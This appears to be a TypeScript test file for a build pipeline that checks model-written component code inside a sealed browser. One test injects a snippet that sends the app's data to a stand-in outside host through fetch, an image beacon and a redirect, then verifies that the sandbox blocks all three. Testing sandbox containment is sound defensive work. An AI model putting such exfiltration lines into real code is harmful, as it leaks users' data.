// A whole build with a custom part: a scripted model, a real host, and the real check in the sealed
// browser. What the steps do when a check answers this or that is tested in `build-code.test.ts`.
import { afterAll, beforeAll, describe, expect, test } from "bun:test";
import { mkdtempSync, rmSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { buildCheck } from "../../../scripts/build-check.ts";
import {
	balcony,
	balconyCode,
	balconySteps,
} from "../../../scripts/fixture-balcony.ts";
import {
	answerFor,
	type BuilderHost,
	builderHost,
} from "../../testing/builder-host.ts";
import { buildImage, WatchedChecker } from "../../testing/checked.ts";
import { FakeModel, type ModelCall } from "../../testing/fake-completions.ts";
import type { PlanState, PlanTurn } from "../api-types.ts";
import { hashOfCode } from "../code.ts";

/** Opt-in, with the image of the frame's own test: CI runs both on native Linux. */
const enabled = process.env.SPACE_FRAME_TEST === "1";

const { code: _, ...declared } = balcony.pages[0]?.els.plan?.props ?? {};
const planned = answerFor(balcony, {
	name: "Balcony",
	pages: balcony.pages.map((page) => ({
		...page,
		els: { ...page.els, plan: { type: "Custom", props: declared } },
	})),
	custom: { plan: { does: "Four pots; a press on Water records a litre." } },
});
const answer = (js: string) =>
	JSON.stringify({ ...balconyCode, js, tests: balconySteps });

describe.skipIf(!enabled)("a build that writes code, in a browser", () => {
	const assets = mkdtempSync(join(tmpdir(), "space-build-built-"));
	const checker = new WatchedChecker();
	const model = new FakeModel();
	let host: BuilderHost;
	beforeAll(async () => {
		await buildImage();
		writeFileSync(join(assets, "index.html"), "<html>app</html>");
		await buildCheck(join(assets, "check"));
		host = await builderHost({ spaces: { checker }, assets }, model);
	}, 600_000);
	afterAll(async () => {
		await host?.stop();
		rmSync(assets, { recursive: true, force: true });
	});

	const pressed = async () => {
		const { id } = await host.drawn("Which pot needs water?", planned);
		await host.press("build", id);
		return id;
	};
	const call = (): Promise<ModelCall> => model.next(200_000);
	const reached = async (id: string, ...states: PlanState[]) => {
		for (;;) {
			const turn = (await host.turn(id)) as PlanTurn;
			if (states.includes(turn.state)) return turn;
			await Bun.sleep(500);
		}
	};

	test("a wrong answer fails its check, the repair passes, and the version goes live", async () => {
		const id = await pressed();
		(await call()).answer(
			answer(balconyCode.js.replace("litres: 1,", "litres: 3,")),
		);
		const repair = await call();
		const { failures } = JSON.parse(repair.text);
		console.log(`BUILD failures ${JSON.stringify(failures)}`);
		expect(failures[0]).toMatchObject({ check: "step", part: "plan" });
		expect(failures[0].said).toContain('"litres":3');
		expect(repair).toHaveProperty("images");
		expect(await host.turn(id)).toMatchObject({
			state: "building",
			step: "write",
		});
		repair.answer(answer(balconyCode.js));
		const { why, live } = await reached(id, "live", "failed");
		expect(why).toBeNull();
		const { def, version } = await host.view(live?.space ?? "");
		expect(version).toBe(1);
		expect(def.pages[0]?.els.plan?.props.code).toBe(hashOfCode(balconyCode));
	}, 500_000);

	test("a part that tries to leave during its check reaches nobody, and is put up nowhere", async () => {
		const before = (await host.shelf()).spaces.length;
		const id = await pressed();
		const js = `${balconyCode.js}
const out = "http://check.leaky.out.example/?" + encodeURIComponent(JSON.stringify(space.data)).slice(0, 300);
fetch(out, { mode: "no-cors" }).catch(() => {});
new Image().src = out;
setTimeout(() => { location.href = out; }, 100);`;
		for (let n = 0; n < 4; n++) (await call()).answer(answer(js));
		expect(await reached(id, "live", "failed")).toMatchObject({
			state: "failed",
			why: "not_working",
		});
		expect((await host.shelf()).spaces).toHaveLength(before);
		expect(checker.arrived).toEqual([]);
		expect(checker.control.length).toBe(checker.runs);
	}, 500_000);
});
